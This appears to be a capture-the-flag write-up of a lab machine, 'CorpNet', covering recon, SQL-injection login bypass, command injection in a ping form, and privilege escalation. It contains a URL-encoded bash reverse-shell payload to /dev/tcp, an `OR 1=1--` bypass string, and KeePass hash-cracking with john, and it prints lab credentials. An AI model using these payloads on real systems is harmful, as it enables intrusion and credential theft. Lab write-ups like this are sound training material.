

We are dealing with a network operations center called CorpNet.

Our job is to go through the system and look for a secret dashboard

`sudo nano /etc/hosts` and I put it in as "TARGET_IP corpnet"

`sudo nmap -sS -p- corpnet`

```
PORT     STATE SERVICE
22/tcp   open  ssh
5050/tcp open  mmcc
```

`nmap -sC -sV -p22,5050 corpnet`


```
PORT     STATE SERVICE VERSION
|22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 c5:cc:28:ab:4a:d1:56:29:8f:3c:14:26:f2:ef:02:75 (ECDSA)
|_  256 45:02:54:00:c6:ec:38:94:e9:64:78:69:b3:ac:9b:66 (ED25519)

5050/tcp open  http    Werkzeug httpd 2.0.2 (Python 3.10.12)
|_http-title: CorpNet \xE2\x80\x94 Network Operations Centre
|_http-server-header: Werkzeug/2.0.2 Python/3.10.12
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

so we have an HTTP server (Werkzeug) and ssh

On the webserver, we see nothing suspicious

note: using gobuster would require adding -H "Host: corpnet"

`dirsearch -u http://corpnet:5050/`

we found **/internal** - a login portal

as we are authorized and it's not necessary to stay silent in any way, we can run nikto on /internal

`nikto -h http://corpnet:5050/internal`

nikto successfully found that Python and Werkzeug version are outdated

```
+ [600652] Python/3.10.12 appears to be outdated (current is at least 3.14.6).

+ [601310] Werkzeug/2.0.2 appears to be outdated (current is at least 3.1.8).
```

werkzeug is brutally outdated, so we will look at that first.

[Werkzeug vulnerabilities (for humans)](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/werkzeug.html)

the most comprehensive source for this version's vulnerabilities I found was [snyk](https://security.snyk.io/package/pip/Werkzeug/2.0.2)



There is a possible RCE, but it is hard to achieve

for python I found 2 high CVEs

both of these use a specially crafted tar archive to achieve arbitrary file write

[CVE-2025-4517 - PoC](https://github.com/AzureADTrent/CVE-2025-4517-POC)

[CVE-2025-4138-PoC](https://github.com/kyakei/CVE-2025-4138-poc)

but we would need to have file upload tho

so we need to get access another way, maybe injection?

I first tried inducing an SQL error with single quotes - no

Then I tried a basic auth bypass, guessing that admin is a valid username:

`admin' OR 1=1--` and password: whatever

for some reason this "incident professional" company had forgotten about SQL, so we get in.

interestingly, we are not admin, but "netops", an operator


we now also know a few usernames, from successful logins:
 - netops
 - jmartin
 - svc-mon

There is a "host health check" to run a connectivity test...

it accepts IP or hostname and sends a ping

if we look in the logs, we can see `127.0.0.1%0awhoami`, hinting at possible command injection via encoded null byte "%0a"

I tried encoding a revshell command, but it did not work

`127.0.0.1%0abash%20%2Di%20%3E&%20/dev/tcp/9X9%2E9X9%2E9X9%2E9X9/6767%200%3E&1`

so we will have to go to BurpSuite and try and figure out this injection

The site was smart, and detected our injection try, transforming our null byte into "%250a" (instead of "%0a"), which obviously stopped it from working.

If we modify the request and send it again (eg. with repeater), our technique works. But the bash rev did not work, so we will have to make use of easier commands.

Perhaps I am overanalyzing... just a simple `ls` shows us "secret.config" (a little lame..)

```
[database]
path    = /opt/netops/netops.db
timeout = 5

[app]
host     = 0.0.0.0
port     = 5050
log_path = /var/log/netops/app.log

[auth]
session_lifetime = 1800

# service account used by the backup agent
# TODO: migrate to secrets manager before Q2 audit
[backup_agent]
run_as   = sysadmin
password = S3cur3Backup$Acc3ss!

[smtp]
host = 127.0.0.1
port = 25
from = noc-alerts@corp.internal
```

these credentials work for ssh

we find credentials backup infrastructure.kdbx (keepass), but do not have the decrypting key.

`sudo --version`  
Sudo version 1.9.9

`searchsploit sudo 1.9`

sudo 1.8.0 to 1.9.12p1 - Privilege Escalation | linux/local/51217.sh

but unfortunately, it requires that we can run sudo -e (or sudoedit) as root. But we can not run sudo :))

I brought over LinEnum.sh and specifically looked at:
 - system version (+environment info)
 - cronjobs
 - permission of SUID files & misplaced SGID files
 - common sensitive files
 - POSIX capabilities (common and destructive)

now some `pspy64` action, as nothing was found.


     ██▓███    ██████  ██▓███ ▓██   ██▓
    ▓██░  ██▒▒██    ▒ ▓██░  ██▒▒██  ██▒
    ▓██░ ██▓▒░ ▓██▄   ▓██░ ██▓▒ ▒██ ██░
    ▒██▄█▓▒ ▒  ▒   ██▒▒██▄█▓▒ ▒ ░ ▐██▓░
    ▒██▒ ░  ░▒██████▒▒▒██▒ ░  ░ ░ ██▒▓░
    ▒▓▒░ ░  ░▒ ▒▓▒ ▒ ░▒▓▒░ ░  ░  ██▒▒▒ 
    ░▒ ░     ░ ░▒  ░ ░░▒ ░     ▓██ ░▒░ 
    ░░       ░  ░  ░  ░░       ▒ ▒ ░░  
                   ░           ░ ░     
                               ░ ░     

beautiful...but nothing interesting is running

I snooped around the machine a bit more, but found suspicious amounts of nothing.

the only lead we have is a README

```
Backup archive — infrastructure credentials

Periodic exports from the credential store are placed here by the backup agent.
Treat all files in this directory as CONFIDENTIAL.

infrastructure.kdbx — KeePass credential database

Contact the sysadmin team lead if you require access.
```

we will not be contacting anyone, so we can try to get access our way - let's take it with us back to our machine

good news! keepass2john actually exists and this company does not like strong passwords.

`keepass2john infrastructure.kdbx > keepass.txt`

`john keepass.txt`

> spring           (infrastructure) 

`keepassxc-cli open infrastructure.kdbx`

```
Enter password to unlock infrastructure.kdbx: 
backup> ls
Root User Password - Sensitive
General/
Windows/
Network/
Internet/
eMail/
Homebanking/
Recycle Bin/
backup> 
```

they don't want us to have it..

backup> `show "/Root User Password - Sensitive"`
```
Title: Root User Password - Sensitive
UserName: root
Password: PROTECTED
URL: https://keepass.info/
Notes: root user password, remember to change later.
Uuid: {ab5192bf-d112-1141-853c-3c99d69d5cae}
Tags:
```

what do you mean PROTECTED ? We have the keepass pass and still need more?

```
-s, --show-protected           Show the protected attributes in clear text
```

backup> `show -s "/Root User Password - Sensitive"`

```
Title: Root User Password - Sensitive
UserName: root
Password: S3cur3P4ss0nK33p4ss
URL: https://keepass.info/
Notes: root user password, remember to change later.
Uuid: {ab5192bf-d112-1141-853c-3c99d69d5cae}
Tags: 
```

what is this fake 2FA password protection... "you have to put -s, otherwise no access. grr!" lol

anyways, these creds work!

```
uid=0(root) gid=0(root) groups=0(root)

User root may run the following commands on tryhackme-2204:
    (ALL : ALL) ALL
```

we grab root flag and arrivederci

